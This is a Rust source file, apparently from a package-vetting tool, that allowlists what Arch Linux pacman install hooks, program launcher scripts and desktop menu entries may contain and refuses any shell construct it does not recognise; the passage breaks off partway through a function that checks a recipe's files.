//! What a recipe's own scripts and menu entries may have in them. Nobody has looked at one that's found by its name, so whatever isn't known here is refused, and nobody has to know what a shell would make of it.

use std::collections::{HashMap, HashSet};

use crate::formats::{bare, has_control, lines, words};

/// What the package has, as far as that's known. Before it's built all of this is only a guess.
pub struct World<'a> {
    /** Whether that's the makers' own program, or what starts it. */ pub runs: &'a dyn Fn(&str) -> bool,
    /** Whether that's theirs. */ pub holds: &'a dyn Fn(&str) -> bool,
    /** Whether they have this one run as root by whoever starts it. */ pub rises: &'a dyn Fn(&str) -> bool,
    /** Whether their own menu entries have such a word. */ pub says: &'a dyn Fn(&str) -> bool,
}
/// Where everything's as it's meant to be.
pub const GUESS: World = World { runs: &|_| true, holds: &|_| true, rises: &|_| true, says: &|w| w.starts_with(['-', 'X']) };

/// What a script begins with that starts a program.
const SHELLS: [&str; 6] = ["#!/bin/sh", "#!/bin/bash", "#!/usr/bin/sh", "#!/usr/bin/bash", "#!/usr/bin/env sh", "#!/usr/bin/env bash"];
pub fn is_shell(s: &str) -> bool { { let l = lines(s).next().unwrap_or(""); SHELLS.contains(&l.strip_suffix(" -e").unwrap_or(l)) } }
/// What pacman may run of a script.
const HOOKS: [&str; 6] = ["pre_install", "post_install", "pre_upgrade", "post_upgrade", "pre_remove", "post_remove"];
/// What a program may be told by its surroundings: how it draws, and that it's packed.
const ENV: [&str; 38] = [
    "ELECTRON_IS_DEV", "ELECTRON_FORCE_IS_PACKAGED", "ELECTRON_OZONE_PLATFORM_HINT", "ELECTRON_TRASH", "CHROME_VERSION_EXTRA", "CHROME_DESKTOP", "NODE_ENV", "MOZ_ENABLE_WAYLAND", "MOZ_LEGACY_PROFILES", "GDK_BACKEND", "GDK_SCALE", "GDK_DPI_SCALE", "GTK_USE_PORTAL", "GTK_CSD", "QT_QPA_PLATFORM", "QT_AUTO_SCREEN_SCALE_FACTOR", "QT_ENABLE_HIGHDPI_SCALING", "QT_SCALE_FACTOR",
    "QT_STYLE_OVERRIDE", "QT_IM_MODULE", "QT_IM_MODULES", "XMODIFIERS", "SDL_VIDEODRIVER", "XDG_SESSION_TYPE", "XDG_CURRENT_DESKTOP", "EGL_PLATFORM", "IBUS_USE_PORTAL", "FONTCONFIG_NO_CHECK_CACHE_VERSION", "WEBKIT_DISABLE_DMABUF_RENDERER", "WEBKIT_DISABLE_COMPOSITING_MODE", "__GL_SHADER_DISK_CACHE", "__NV_DISABLE_EXPLICIT_SYNC", "_JAVA_AWT_WM_NONREPARENTING", "APPDIR", "APPIMAGELAUNCHER_DISABLE", "DESKTOPINTEGRATION", "DISABLE_AUTO_UPDATE", "DISABLE_UPDATE_CHECK",
];
/// What a program may be told in its line, besides what its makers' own menu entries say.
const OPTIONS: [&str; 22] = [
    "--ozone-platform=wayland", "--ozone-platform=x11", "--ozone-platform-hint=auto", "--enable-features=UseOzonePlatform", "--enable-features=WaylandWindowDecorations", "--enable-wayland-ime", "--wayland-text-input-version=3", "--disable-features=Vulkan", "--new-window", "--new-instance", "--incognito", "--private-window", "--blank-window", "--ProfileManager", "--open-url", "--uri=%U", "--uri=%u", "--url=%u", "-url", "-compose", "-addressbook", "--",
];

/// The shell's own words, which it takes before any program of that name.
const OWN: [&str; 26] = ["eval", "source", ".", "command", "builtin", "trap", "alias", "enable", "hash", "read", "printf", "declare", "typeset", "readonly", "local", "let", "shopt", "bind", "complete", "time", "coproc", "function", "select", "while", "until", "case"];

/// A script in its words. What isn't plain text in them stands between two signs that no script has in it.
#[derive(Clone, Debug, PartialEq)]
enum T { Word { s: String, /** Without quotes, and so an `if` is one. */ bare: bool, /** It gives a variable its value. */ sets: bool }, Op(&'static str), End }
/// A variable, what a command says, and several at once.
const VAR: char = '\x01'; const SAID: char = '\x02'; const ALL: char = '\x03'; const OVER: char = '\x04'; const NEXT: char = '\x05';
fn var(n: &str) -> String { format!("{VAR}{n}{OVER}") }
/// One variable and nothing else.
fn only(s: &str) -> Option<&str> { s.strip_prefix(VAR)?.strip_suffix(OVER).filter(|n| !n.contains([VAR, SAID, ALL, OVER])) }
fn is_text(s: &str) -> bool { !s.contains([VAR, SAID, ALL]) }
fn is_name(s: &str) -> bool { !s.is_empty() && !s.starts_with(|c: char| c.is_ascii_digit()) && s.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_') }

/// The user's own folder for settings, in every way it's written.
const HOMES: [&str; 5] = ["~/.config}", "$HOME/.config}", "${HOME}/.config}", "\"$HOME/.config\"}", "\"${HOME}/.config\"}"];
/// How the lines that say something are told from the others in a list of settings. That's no text, so it's put as one.
const NOTES: [&str; 3] = ["^[[:space:]]*(#|$)", "^[[:space:]]*#.*", "^[[:space:]]*#"];

/// A blank that isn't one to a shell. In what root runs it's only there to be read.
fn is_foreign(c: char) -> bool { !c.is_ascii() && c.is_whitespace() }

struct Reader { c: Vec<char>, i: usize, deep: u8, /** For pacman, as root. */ root: bool }
fn read(s: &str, root: bool) -> Option<Vec<T>> {
    if s.len() > 1 << 16 || has_control(s) { return None; }
    let s = NOTES.iter().fold(s.to_owned(), |s, n| s.replace(&format!("=~ {n}"), "=~ '#'"));
    Reader { c: s.chars().collect(), i: 0, deep: 0, root }.all('\0')
}
impl Reader {
    fn at(&self, n: usize) -> char { self.c.get(self.i + n).copied().unwrap_or('\0') }
    fn is_over(c: char) -> bool { matches!(c, ' ' | '\t' | '\n' | ';' | '&' | '|' | '<' | '>' | '(' | ')' | '\0') }
    /// Up to this sign, `\0` for the end of it all.
    fn all(&mut self, end: char) -> Option<Vec<T>> {
        let mut v = vec![];
        self.deep += 1;
        if self.deep > 8 { return None; }
        loop {
            match (self.at(0), self.at(1)) {
                (c, _) if c == end => { self.i += 1; self.deep -= 1; return Some(v); }
                (' ' | '\t', _) => self.i += 1,
                ('\\', '\n') => self.i += 2,
                (';', ';') => return None,
                ('\n' | ';', _) => { v.push(T::End); self.i += 1; }
                ('#', _) => while !matches!(self.at(0), '\n' | '\0') { if self.root && is_foreign(self.at(0)) { return None; } self.i += 1; },
                ('&', '&') => { v.push(T::Op("&&")); self.i += 2; }
                ('|', '|') => { v.push(T::Op("||")); self.i += 2; }
                ('|', _) => { v.push(T::Op("|")); self.i += 1; }
                ('>', _) => { self.i += 1; self.away()?; }
                ('&' | '1' | '2', '>') => { self.i += 2; self.away()?; }
                ('<', '<') if self.at(2) == '<' => { v.push(T::Op("<<<")); self.i += 3; }
                ('<', '<') if end == '\0' => { self.i += 2; self.here()?; v.extend([T::Op("<<"), T::End]); }
                ('<', c) if c != '<' && c != '(' && c != '&' && c != '>' => { v.push(T::Op("<")); self.i += 1; }
                ('(', ')') => { v.push(T::Op("()")); self.i += 2; }
                _ => v.push(self.word()?),
            }
        }
    }
    /// Output nobody gets, or where errors go. Never a file.
    fn away(&mut self) -> Option<()> {
        if self.at(0) == '&' && matches!(self.at(1), '1' | '2') && Self::is_over(self.at(2)) { self.i += 2; return Some(()); }
        while matches!(self.at(0), ' ' | '\t') { self.i += 1; }
        (self.word()? == T::Word { s: "/dev/null".into(), bare: true, sets: false }).then_some(())
    }
    /// Text that goes on until a line says it's over.
    fn here(&mut self) -> Option<()> {
        while matches!(self.at(0), ' ' | '\t') { self.i += 1; }
        let line = |i: usize| self.c[i.min(self.c.len())..].iter().take_while(|c| **c != '\n').collect::<String>();
        let first = line(self.i);
        let name = first.trim_end_matches([' ', '\t']);
        let end = ['\'', '"'].iter().find_map(|q| name.strip_prefix(*q)?.strip_suffix(*q)).unwrap_or(name);
        if !is_name(end) { return None; }
        let mut i = self.i + first.chars().count() + 1;
        while i < self.c.len() {
            let l = line(i);
            i += l.chars().count();
            if l == end { self.i = i; return Some(()); }
            if end == name && l.contains(['$', '`', '\\']) { return None; }
            i += 1;
        }
        None
    }
    fn word(&mut self) -> Option<T> {
        let whole: String = self.c[self.i.min(self.c.len())..].iter().take_while(|c| !Self::is_over(**c)).collect();
        if ["[", "]", "[[", "]]", "{", "}", "!", "=~"].contains(&whole.as_str()) { self.i += whole.len(); return Some(T::Word { s: whole, bare: true, sets: false }); }
        let (mut s, mut bare, mut sets, from) = (String::new(), true, false, self.i);
        loop {
            match self.at(0) {
                c if Self::is_over(c) => break,
                '\'' => { bare = false; self.i += 1; while self.at(0) != '\'' { if self.at(0) == '\0' { return None; } s.push(self.at(0)); self.i += 1; } self.i += 1; }
                '"' => { bare = false; self.i += 1; self.quoted(&mut s)?; }
                '$' => { bare = false; self.variable(&mut s)?; }
                '~' if self.at(1) == '/' && (self.i == from || sets && s.ends_with('=')) => { bare = false; s += &var("HOME"); self.i += 1; }
                '=' if bare && !sets && is_name(s.strip_suffix('+').unwrap_or(&s)) => {
                    (sets, self.i) = (true, self.i + 1);
                    s.push('=');
                    if self.at(0) == '(' { self.i += 1; let v = Self::joined(&self.all(')')?)?; s += &format!("{ALL}{v}{OVER}"); break; }
                }
                c if c.is_ascii_alphanumeric() || "_./:=+,@%-".contains(c) => { s.push(c); self.i += 1; }
                _ => return None,
            }
        }
        (self.i > from && Self::is_over(self.at(0))).then_some(T::Word { s, bare, sets })
    }
    fn quoted(&mut self, s: &mut String) -> Option<()> {
        loop {
            match (self.at(0), self.at(1)) {
                ('"', _) => { self.i += 1; return Some(()); }
                ('\0' | '`', _) | ('\\', '\n') => return None,
                // In some encodings it may be half of the sign before it.
                ('\\', _) if !self.c[self.i - 1].is_ascii() => return None,
                ('\\', c @ ('"' | '\\' | '$' | '`')) => { s.push(c); self.i += 2; }
                ('$', _) => self.variable(s)?,
                (c, _) => { s.push(c); self.i += 1; }
            }
        }
    }
    fn joined(v: &[T]) -> Option<String> { v.iter().map(|t| match t { T::Word { s, .. } => Some(s.as_str()), T::Op(o) => Some(*o), T::End => None }).collect::<Option<Vec<_>>>().map(|v| v.join(&NEXT.to_string())) }
    fn variable(&mut self, s: &mut String) -> Option<()> {
        let name = |i: usize| self.c[i.min(self.c.len())..].iter().take_while(|c| c.is_ascii_alphanumeric() || **c == '_').collect::<String>();
        match (self.at(1), self.at(2)) {
            ('(', '(') => return None,
            ('(', _) => { self.i += 2; let v = self.all(')')?; *s += &format!("{SAID}{}{OVER}", Self::joined(&v)?); }
            (c @ ('@' | '1' | '2'), _) => { *s += &var(&c.to_string()); self.i += 2; }
            ('{', c) => {
                let n = if matches!(c, '@' | '1' | '2') { c.to_string() } else { name(self.i + 2) };
                let rest: String = self.c[(self.i + 2 + n.len()).min(self.c.len())..].iter().take(200).collect();
                // One that has no value yet gets the usual one.
                let end = if rest.starts_with('}') { 1 } else if rest.starts_with("[@]}") { 4 } else {
                    let o = rest.strip_prefix(':').unwrap_or(&rest).strip_prefix('-')?;
                    let home = HOMES.iter().find(|h| o.starts_with(**h)).map(|h| h.len());
                    if (n == "XDG_CONFIG_HOME") != home.is_some() { return None; }
                    rest.len() - o.len() + home.or_else(|| o.find('}').filter(|i| o[..*i].bytes().all(|b| b.is_ascii_alphanumeric() || b"_.:-".contains(&b))).map(|i| i + 1))?
                };
                if n.is_empty() || n != "@" && n != "1" && n != "2" && !is_name(&n) { return None; }
                *s += &var(&n);
                self.i += 2 + n.len() + end;
            }
            _ => { let n = name(self.i + 1); if !is_name(&n) { return None; } *s += &var(&n); self.i += 1 + n.len(); }
        }
        Some(())
    }
}

/// Goes through a script, in the order in which it's run. What's wrong with it is what comes out if there's something.
struct Script<'a> { t: Vec<T>, i: usize, /** For pacman, as root. */ root: bool, /** What may not be run is deeper than what always is. */ deep: usize, world: &'a World<'a>, /** What a variable is, or nothing if that's only something for the program. */ vars: HashMap<String, Option<String>>, /** The folder it's in. */ at: Option<String>, /** What only says something in colour. */ says: Vec<&'static str> }
type R<X> = Result<X, String>;
fn no<X>(w: &[&T]) -> R<X> { Err(w.iter().map(|t| match t { T::Word { s, .. } => s.replace([VAR, SAID, ALL, OVER], "").replace(NEXT, " "), T::Op(o) => (*o).into(), T::End => ";".into() }).collect::<Vec<_>>().join(" ")) }

/// How many recipes give colour to what they say, with or without `_` before the names. It's known line for line, and does nothing else.
const COLOURS: [&str; 4] = [r#"all_off="$(tput sgr0)""#, r#"bold="${all_off}$(tput bold)""#, r#"blue="${bold}$(tput setaf 4)""#, r#"yellow="${bold}$(tput setaf 3)""#];
const SAYERS: [(&str, &str); 5] = [
    ("note", r#"printf "${blue}==>${yellow} NOTE:${bold} %s${all_off}\n" "$1""#), ("note", r#"printf "${blue}==>${yellow} NOTE:${bold} $1${all_off}\n""#), ("note", r#"printf "%s==>%s NOTE:%s %s%s\n" "${blue}" "${yellow}" "${bold}" "$1" "${all_off}""#),
    ("msg_blue", r#"printf "${blue}==>${bold} $1${all_off}\n""#), ("msg_blue", r#"printf "%s==>%s %s%s\n" "${blue}" "${bold}" "$1" "${all_off}""#),
];
/// What comes after that, and what may be used of it.
fn coloured(script: &str) -> (&str, Vec<&'static str>) {
    let (mut rest, mut says) = (script, vec![]);
    let line = |s: &str| { let l = bare(lines(s).next().unwrap_or("")); l.strip_prefix('_').unwrap_or(l).replace("${_", "${") };
    let after = |s: &'_ str| s.find('\n').map_or(s.len(), |i| i + 1);
    while !rest.is_empty() {
        let l = line(rest);
        let more = &rest[after(rest)..];
        if l.is_empty() || l.starts_with('#') || COLOURS.contains(&l.as_str()) { rest = more; continue; }
        let last = &more[after(more)..];
        let Some((n, _)) = SAYERS.iter().find(|(n, b)| l == format!("{n}() {{") && line(more) == *b && line(last) == "}") else { break };
        says.push(*n);
        rest = &last[after(last)..];
    }
    (rest, says)
}

/// What's wrong with a script that pacman runs as root.
pub fn as_root(script: &str, world: &World) -> Option<String> {
    let (rest, says) = coloured(script);
    if has_control(script) || script[..script.len() - rest.len()].contains(is_foreign) { return Some("?".into()); }
    let mut s = Script { says, t: match read(rest, true) { Some(t) => t, None => return Some("?".into()) }, i: 0, root: true, deep: 0, world, vars: HashMap::new(), at: None };
    let mut seen = HashSet::new();
    loop {
        s.gap();
        let Some(T::Word { s: name, bare: true, .. }) = s.t.get(s.i).cloned() else { return s.t.get(s.i).and_then(|t| no::<()>(&[t]).err()) };
        s.i += 1;
        if !HOOKS.contains(&name.as_str()) || !seen.insert(name.clone()) || s.t.get(s.i) != Some(&T::Op("()")) { return Some(name); }
        s.i += 1;
        s.gap();
        if !s.is("{") { return Some(name); }
        s.i += 1;
        if let Err(w) = s.list(&["}"]) { return Some(w); }
        if !matches!(s.t.get(s.i), None | Some(T::End)) { return Some(name); }
    }
}
/// What's wrong with a script that starts a program.
pub fn no_start(script: &str, world: &World) -> Option<String> {
    if !is_shell(script) { return Some("?".into()); }
    let Some(t) = read(script, false) else { return Some("?".into()) };
    Script { t, i: 0, root: false, deep: 0, world, vars: HashMap::new(), at: None, says: vec![] }.list(&[""]).err()
}
const KEYS: [&str; 21] = ["Version", "Encoding", "Name", "GenericName", "Comment", "Keywords", "Icon", "Terminal", "Categories", "MimeType", "StartupNotify", "StartupWMClass", "NoDisplay", "Hidden", "OnlyShowIn", "NotShowIn", "TryExec", "Path", "Actions", "PrefersNonDefaultGPU", "SingleMainWindow"];
/// What's wrong with a menu entry.
pub fn odd_entry(text: &str, world: &World) -> Option<String> {
    let mut any = false;
    for l in lines(text).map(bare).filter(|l| !l.is_empty() && !l.starts_with('#')) {
        let bad = || Some(l.chars().take(200).collect());
        if l.contains(char::is_control) { return bad(); }
        if l == "[Desktop Entry]" || l.starts_with("[Desktop Action ") && l.ends_with(']') { any = true; continue; }
        let Some((k, v)) = l.split_once('=').map(|(k, v)| (bare(k), bare(v))).filter(|_| any) else { return bad() };
        let (name, lang) = k.split_once('[').map_or((k, ""), |(n, l)| (n, l));
        // Some would run what's in one that's called `Name[$e]`.
        if name.is_empty() || !name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-') || !lang.is_empty() && !lang.strip_suffix(']').is_some_and(|l| l.bytes().all(|b| b.is_ascii_alphanumeric() || b"_-@.".contains(&b))) { return bad(); }
        let ok = match name {
            "Type" => v == "Application", "URL" => false, "DBusActivatable" => v != "true",
            "Exec" => lang.is_empty() && crate::entry::words(v).is_some_and(|w| { let w: Vec<T> = w.into_iter().map(|s| T::Word { sets: crate::entry::is_set(&s).is_some(), bare: true, s }).collect(); Script { t: vec![], i: 0, root: false, deep: 0, world, vars: HashMap::new(), at: None, says: vec![] }.run(&w.iter().collect::<Vec<_>>()).is_ok() }),
            // Only some desktops know these, and to one they mean to run it as root.
            _ if name.starts_with("X-KDE-") => (world.says)(l),
            _ => name.starts_with("X-") || KEYS.contains(&name),
        };
        if !ok { return bad(); }
    }
    (!any).then(|| "?".into())
}

impl Script<'_> {
    fn is(&self, w: &str) -> bool { matches!(self.t.get(self.i), Some(T::Word { s, bare: true, .. }) if s == w) }
    fn gap(&mut self) { while self.t.get(self.i) == Some(&T::End) { self.i += 1; } }
    /// Commands up to one of these words, `""` for the end of it all. Which one it was.
    fn list<'b>(&mut self, ends: &[&'b str]) -> R<&'b str> {
        loop {
            self.gap();
            if self.i >= self.t.len() { return if ends == [""] { Ok("") } else { Err("?".into()) }; }
            if let Some(e) = ends.iter().find(|e| self.is(e)) { self.i += 1; return Ok(e); }
            let deep = self.deep;
            loop {
                self.one()?;
                match self.t.get(self.i) { Some(T::Op("&&" | "||")) => { self.i += 1; self.gap(); self.deep += 1; } None | Some(T::End) => break, Some(t) => return no(&[t]) }
            }
            self.deep = deep;
        }
    }
    fn one(&mut self) -> R<()> {
        while self.is("!") { self.i += 1; }
        if self.deep > 50 { return Err("?".into()); }
        let block = ["if", "for", "{"].iter().find(|w| self.is(w));
        if let Some(b) = block {
            self.i += 1;
            self.deep += 1;
            match *b {
                "if" => { self.list(&["then"])?; loop { match self.list(&["else", "elif", "fi"])? { "fi" => break, "elif" => { self.list(&["then"])?; } _ => {} } } }
                "{" => { self.list(&["}"])?; }
                _ => {
                    let from = self.i;
                    while matches!(self.t.get(self.i), Some(T::Word { .. })) { self.i += 1; }
                    let w: Vec<String> = self.t[from..self.i].iter().map(|t| if let T::Word { s, .. } = t { self.full(s) } else { String::new() }).collect();
                    let known = |s: &String| self.is_told(s) || is_settings(s);
                    let (Some(n), Some("in")) = (w.first().filter(|n| !self.root && is_own(n) && !matches!(self.vars.get(*n), Some(Some(_)))), w.get(1).map(String::as_str)) else { return no(&self.t[from..self.i].iter().collect::<Vec<_>>()) };
                    if !w[2..].iter().all(known) { return no(&self.t[from..self.i].iter().collect::<Vec<_>>()); }
                    // Each of them is a place for settings, or none is.
                    let v = w.get(2).filter(|_| w[2..].iter().all(|s| is_settings(s))).cloned();
                    self.vars.insert(n.clone(), v);
                    self.gap();
                    if !self.is("do") { return Err(n.clone()); }
                    self.i += 1;
                    self.list(&["done"])?;
                }
            }
            self.deep -= 1;
            return Ok(());
        }
        let from = self.i;
        while matches!(self.t.get(self.i), Some(T::Word { .. } | T::Op("<" | "<<" | "<<<"))) { self.i += 1; }
        let w = self.t[from..self.i].to_vec();
        let w: Vec<&T> = w.iter().collect();
        if w.is_empty() { return self.t.get(self.i).map_or(Err("?".into()), |t| no(&[t])); }
        if self.root { self.harmless(&w) } else { self.starts(&w) }
    }

    /// Whether root may run it.
    fn harmless(&self, w: &[&T]) -> R<()> {
        if let [T::Word { s, bare: true, .. }, T::Op("<<")] = w && s == "cat" { return Ok(()); }
        let a: Vec<&str> = w.iter().map_while(|t| if let T::Word { s, .. } = t { Some(s.as_str()) } else { None }).collect();
        if a.len() < w.len() || !matches!(w[0], T::Word { bare: true, .. }) { return no(w); }
        let (name, a) = (a[0], &a[1..]);
        // What they're given makes no difference, as none may look at it.
        if HOOKS.contains(&name) && a.iter().all(|a| is_text(a) || matches!(only(a), Some("@" | "1" | "2"))) { return Ok(()); }
        if !a.iter().all(|a| is_text(a)) || !["echo", "printf"].contains(&name) && !self.says.contains(&name) && a.iter().any(|a| a.contains(is_foreign)) { return no(w); }
        let options = |s: &str, a: &str| a.starts_with('-') && a.len() > 1 && a[1..].chars().all(|c| s.contains(c));
        let path = |p: &str, ends: &[&str]| ends.contains(&p.trim_start_matches('/').trim_end_matches('/'));
        let ok = match name {
            "echo" => true,
            n if self.says.contains(&n) => matches!(a, [t] if !t.contains(['%', '\\'])),
            // Some of what it can do is to set a variable.
            "printf" => a.first().is_some_and(|f| !f.starts_with('-') && f.split('%').skip(1).all(|p| p.starts_with(['s', 'b']))),
            ":" | "true" | "false" => a.is_empty(),
            "return" | "exit" => a.is_empty() || a == ["0"],
            "[" | "[[" => is_test(name, a),
            "command" => matches!(a, ["-v", _]),
            "unshare" => a == ["--user", "true"],
            "update-desktop-database" => a.iter().all(|a| options("qv", a) || path(a, &["usr/share/applications"])),
            "update-mime-database" => matches!(a, [p] if path(p, &["usr/share/mime"])),
            "gtk-update-icon-cache" | "gtk4-update-icon-cache" => a.iter().all(|a| options("qtf", a) || ["--quiet", "--force", "--ignore-theme-index"].contains(a) || path(a, &["usr/share/icons/hicolor"])),
            "glib-compile-schemas" => matches!(a, [p] if path(p, &["usr/share/glib-2.0/schemas"])),
            "xdg-icon-resource" | "xdg-desktop-menu" => a == ["forceupdate"],
            "fc-cache" => a.iter().all(|a| options("fsv", a)),
            "systemd-sysusers" => a.is_empty(), "systemd-tmpfiles" => a == ["--create"], "systemctl" => a == ["daemon-reload"], "udevadm" => matches!(a, ["control", "--reload" | "--reload-rules"]),
            "chmod" => match a { ["755" | "0755" | "+x" | "a+x", p] => (self.world.holds)(p), ["4755" | "u+s", p] => p.ends_with("/chrome-sandbox") && (self.world.rises)(p), _ => false },
            _ => false,
        };
        if ok { Ok(()) } else { no(w) }
    }

    /// With the values of those that have one.
    fn full(&self, s: &str) -> String { self.vars.iter().filter_map(|(n, v)| Some((var(n), v.as_ref()?))).fold(s.to_owned(), |s, (n, v)| s.replace(&n, v)) }
    /// Only what the user has written into the settings, or what's in order to be told.
    fn is_told(&self, s: &str) -> bool {
        let known = |n: &str| self.vars.get(n) == Some(&None);
        s.is_empty() || only(s) == Some("@") || self.is_option(s) || is_said(s) || s.starts_with(VAR) && s.split([VAR, OVER]).enumerate().all(|(i, p)| if i % 2 == 1 { known(p) } else { p.trim_matches(' ').is_empty() })
    }
    fn is_option(&self, s: &str) -> bool { OPTIONS.contains(&s) || is_text(s) && !s.contains(['/', '$']) && (self.world.says)(s) }
    /// `s` is that of a variable others may see.
    fn is_shown(&self, n: &str, s: &str) -> bool { ENV.contains(&n) && (only(s) == Some(n) || is_text(s) && (!s.contains('/') || s == "/dev/null" || (self.world.holds)(s))) }
    fn set(&mut self, w: &str, shown: bool) -> bool {
        let Some((n, v)) = w.split_once('=') else { return false };
        let (n, more, v) = (n.trim_end_matches('+'), n.ends_with('+'), self.full(v));
        // The user's own folder for settings stays where it is.
        if n == "XDG_CONFIG_HOME" { return !more && is_settings(&v) && v.ends_with(OVER); }
        if shown || !is_own(n) { if more || !self.is_shown(n, &v) { return false; } } else if let Some(a) = v.strip_prefix(ALL).and_then(|a| a.strip_suffix(OVER)) { if !a.split(NEXT).all(|a| self.is_told(a)) { return false; } self.vars.insert(n.into(), None); return true; }
        // One in capitals may be there already, and others look for it then.
        if is_text(&v) && v.contains('/') && !n.contains(|c: char| c.is_ascii_lowercase()) && !(self.world.holds)(&v) { return false; }
        let old = self.vars.get(n).cloned();
        let sure = self.deep == 0 && !more;
        // What's set only sometimes could be what a path begins with.
        if !sure && matches!(&old, Some(Some(o)) if !o.is_empty()) { return false; }
        let v = if sure && (is_text(&v) || is_settings(&v)) { Some(v) } else if self.is_told(&v) || shown { None } else { return false };
        self.vars.insert(n.into(), v);
        true
    }
    /// Whether that's something a program is started with.
    fn starts(&mut self, w: &[&T]) -> R<()> {
        let a: Vec<String> = w.iter().map(|t| match t { T::Word { s, .. } => self.full(s), T::Op(o) => (*o).into(), T::End => String::new() }).collect();
        let a: Vec<&str> = a.iter().map(String::as_str).collect();
        let sets = |t: &&T| matches!(t, T::Word { sets: true, .. });
        let raw = |t: &T| if let T::Word { s, .. } = t { s.clone() } else { String::new() };
        let bare = matches!(w[0], T::Word { bare: true, .. });
        let words = w.iter().all(|t| matches!(t, T::Word { .. }));
        let ok = match a[0] {
            _ if w.iter().all(|t| sets(&t)) => w.iter().all(|t| self.set(&raw(t), false)),
            _ if !bare => return self.run(w),
            "export" => w[1..].iter().all(|t| sets(&t) && self.set(&raw(t), true)),
            "set" => a[1..].iter().all(|a| ["-e", "-u", "-eu", "-euo", "-o", "pipefail"].contains(a)),
            "echo" => words && a.iter().all(|a| !a.contains([SAID, ALL])),
            ":" | "true" => a.len() == 1,
            "exit" => matches!(a[1..], [] | ["0" | "1"]),
            "[" | "[[" | "test" => words && is_test(a[0], &a[1..]),
            "cd" => { let ok = matches!(a[1..], [p] if is_text(p) && p.starts_with('/') && (self.world.holds)(p)); self.at = (ok && self.deep == 0).then(|| a[1].trim_end_matches('/').to_owned()); ok }
            "unset" => a[1..].iter().all(|n| is_name(n)) && { for n in &a[1..] { self.vars.insert((*n).into(), None); } true },
            "mapfile" | "readarray" => { let a = if a.get(1) == Some(&"-t") { &a[2..] } else { &a[1..] }; let ok = matches!(a, [n, "<", f] if is_own(n) && is_settings(f)) || matches!(a, [n, "<<<", s] if is_own(n) && is_said(s)); if ok { self.vars.insert(a[0].into(), None); } ok }
            _ => return self.run(w),
        };
        if ok { Ok(()) } else { no(w) }
    }
    /// A program that's in the package, or the system's own for one that is.
    fn run(&self, w: &[&T]) -> R<()> {
        let mut v: Vec<(String, bool)> = vec![];
        for t in w { let T::Word { s, sets, .. } = t else { return no(w) }; v.push((self.full(s), *sets)); }
        let mut v = &v[..];
        for p in ["exec", "env"] { if v.first().is_some_and(|f| f.0 == p || f.0 == format!("/usr/bin/{p}")) { v = &v[1..]; } }
        while let Some((s, true)) = v.first() { let (n, x) = s.split_once('=').unwrap_or(("", "")); if !self.is_shown(n, x) { return no(w); } v = &v[1..]; }
        let Some((p, _)) = v.first().filter(|p| is_text(&p.0)) else { return no(w) };
        let p = match (p.strip_prefix("./"), &self.at) { (Some(p), Some(d)) => format!("{d}/{p}"), (Some(_), None) => return no(w), _ if p.starts_with('/') => p.clone(), _ if !p.contains('/') && !OWN.contains(&p.as_str()) => format!("/usr/bin/{p}"), _ => return no(w) };
        let mut args = &v[1..];
        let field = |s: &str| ["%u", "%U", "%f", "%F", "%i", "%c", "%k"].contains(&s);
        if is_electron(&p) || p == "/usr/bin/java" {
            // Its options first, then the program.
            while let Some((o, _)) = args.first().filter(|o| o.0 == "-jar" || o.0.starts_with("--") && self.is_option(&o.0) || o.0.starts_with(VAR) && self.is_told(&o.0) && only(&o.0) != Some("@")) { args = &args[1..]; if o == "-jar" { break; } }
            if !args.first().is_some_and(|a| is_text(&a.0) && a.0.starts_with('/') && (self.world.holds)(&a.0)) { return no(w); }
            args = &args[1..];
        } else if !(self.world.runs)(&p) { return no(w); }
        if args.iter().all(|a| self.is_told(&a.0) || field(&a.0)) { Ok(()) } else { no(w) }
    }
}
/// Only asks, and nothing in it is worked out.
fn is_test(how: &str, a: &[&str]) -> bool {
    let a = match (how, a) { ("[", [a @ .., "]"]) | ("[[", [a @ .., "]]"]) | ("test", a) => a, _ => return false };
    let a = if a.first() == Some(&"!") { &a[1..] } else { a };
    a.iter().all(|a| !a.contains([SAID, ALL])) && match a { [o, _] => ["-f", "-r", "-e", "-s", "-d", "-x", "-L", "-h", "-n", "-z"].contains(o), [_, "=" | "==" | "!=", _] | [_, "=~", "#"] => true, _ => false }
}
/// The system's own Electron, whichever it is.
fn is_electron(p: &str) -> bool { let n = |s: &str| s.strip_prefix("electron").is_some_and(|n| n.bytes().all(|b| b.is_ascii_digit())); p.strip_prefix("/usr/bin/").is_some_and(n) || p.strip_prefix("/usr/lib/").and_then(|p| p.strip_suffix("/electron")).is_some_and(n) }
/// A file or a folder in the user's own one for settings.
fn is_settings(s: &str) -> bool { [var("XDG_CONFIG_HOME"), format!("{}/.config", var("HOME"))].iter().filter_map(|d| s.strip_prefix(d.as_str())).any(|r| r.is_empty() || r.starts_with('/') && !r.contains("..") && r.bytes().all(|b| b.is_ascii_alphanumeric() || b"/._@-".contains(&b))) }
/// What's in one of them, without the notes.
fn is_said(s: &str) -> bool {
    let Some(s) = s.strip_prefix(SAID).and_then(|s| s.strip_suffix(OVER)) else { return false };
    let lines = |v: &[&str]| matches!(v, ["grep", "-v", "^#" | "^[[:space:]]*#", f] if is_settings(f)) || matches!(v, ["cat", f] | ["sed", "s/#.*//", f] if is_settings(f));
    let v: Vec<&str> = s.split(NEXT).collect();
    lines(&v) || matches!(&v[..], [a @ .., "|", "tr", "\\n", " "] | [a @ .., "|", "grep", "-v", "^[[:space:]]*$"] if lines(a))
}
/// A name for the script's own use, that no other program looks for.
fn is_own(n: &str) -> bool { is_name(n) && !ENV.contains(&n) && !n.ends_with("_proxy") && (n.contains(|c: char| c.is_ascii_lowercase()) || ["FLAG", "CONF", "FILE", "LINE", "LIST", "ARGS"].iter().any(|w| n.contains(w)) && !["LD_", "PATH", "MODULE", "OPTIONS", "OPTS", "HIST", "BASH"].iter().any(|w| n.contains(w))) }

/// Those that need more than what the makers give out, or change it. Only to say so before it's downloaded: whether it's right shows once it's built.
const CHANGERS: [&str; 19] = ["patch", "patchelf", "chrpath", "asar", "bspatch", "xdelta3", "gcc", "g++", "cc", "clang", "make", "cmake", "meson", "ninja", "cargo", "go", "npm", "npx", "git"];
/// Why a recipe with these files can't come to anything. `scripts` are those that pacman runs.
pub fn unfit(files: &[(String, Vec<u8>)], scripts: &[String]) -> Option<String> {
    for (name, b) in files {
        let text = String::from_utf8_lossy(b);
        let low = name.to_ascii_lowercase();
        let end = low.rsplit_once('.').map_or("", |e| e.1);
